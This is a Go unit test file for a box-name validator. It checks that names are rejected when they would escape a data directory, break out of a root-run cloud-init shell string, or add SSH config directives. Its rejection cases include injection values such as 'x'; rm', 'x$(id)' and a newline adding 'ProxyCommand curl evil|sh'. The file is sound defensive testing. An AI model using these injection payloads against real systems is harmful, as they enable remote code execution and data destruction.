package boxname_test

import (
	"strings"
	"testing"

	"github.com/plombardi89/codebox/internal/boxname"
)

func TestValidate_Accepts(t *testing.T) {
	t.Parallel()

	tests := []struct{ name, box string }{
		{"single letter", "a"},
		{"single digit", "0"},
		{"interior hyphen", "my-box"},
		{"maximum length", strings.Repeat("a", boxname.MaxLen)},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			if err := boxname.Validate(tt.box); err != nil {
				t.Errorf("Validate(%q) = %v, want nil", tt.box, err)
			}
		})
	}
}

// TestValidate_Rejects covers each context a name is interpolated into
// unescaped; see the package comment.
func TestValidate_Rejects(t *testing.T) {
	t.Parallel()

	tests := []struct{ name, box string }{
		{"empty", ""},
		// datadir.RemoveBoxDir calls os.RemoveAll(filepath.Join(dataDir,
		// name)), and Join cleans away "..", so an unvalidated name escaped
		// the data directory entirely.
		{"parent directory", ".."},
		{"absolute path", "/etc/passwd"},
		// The name is interpolated into a single-quoted shell string in the
		// cloud-init runcmd block, which runs as root on first boot.
		{"closing quote", "x'; rm"},
		{"backticks", "x`whoami`"},
		{"command substitution", "x$(id)"},
		// The generated SSH config is read by ssh, and may be Include-d by
		// ~/.ssh/config: a newline adds directives such as ProxyCommand, a
		// space adds host patterns.
		{"newline", "x\n    ProxyCommand curl evil|sh"},
		{"space", "with space"},
		// The name must be a DNS label for the MagicDNS hostname and a valid
		// cloud resource name; a leading hyphen also reads as a flag.
		{"leading hyphen", "-leading"},
		{"trailing hyphen", "trailing-"},
		{"uppercase", "UPPER"},
		{"too long", strings.Repeat("a", boxname.MaxLen+1)},
		// <dataDir>/profiles holds box profiles, not a box.
		{"reserved", "profiles"},
		// <dataDir>/mutagen holds file sync's mutagen daemon, which removing
		// the box's directory would remove too.
		{"reserved for file sync", "mutagen"},
	}

	for _, tt := range tests {
		t.Run(tt.name, func(t *testing.T) {
			t.Parallel()

			if err := boxname.Validate(tt.box); err == nil {
				t.Errorf("Validate(%q) = nil, want an error", tt.box)
			}
		})
	}
}

// TestValidate_ErrorMessageSuggestsValidName keeps the failure actionable: the
// message should offer a usable alternative rather than only stating a rule.
func TestValidate_ErrorMessageSuggestsValidName(t *testing.T) {
	t.Parallel()

	tests := []struct {
		input string
		want  string
	}{
		{"My Box", "my-box"},
		{"UPPER", "upper"},
		{"under_score", "under-score"},
		{"!!!", "mybox"},
	}

	for _, tt := range tests {
		t.Run(tt.input, func(t *testing.T) {
			t.Parallel()

			err := boxname.Validate(tt.input)
			if err == nil {
				t.Fatalf("Validate(%q) = nil, want an error", tt.input)
			}

			if !strings.Contains(err.Error(), tt.want) {
				t.Errorf("Validate(%q) error = %q, want it to suggest %q", tt.input, err, tt.want)
			}

			// Whatever we suggest must itself be valid, or the advice is wrong.
			if err := boxname.Validate(tt.want); err != nil {
				t.Errorf("suggested name %q is not itself valid: %v", tt.want, err)
			}
		})
	}
}
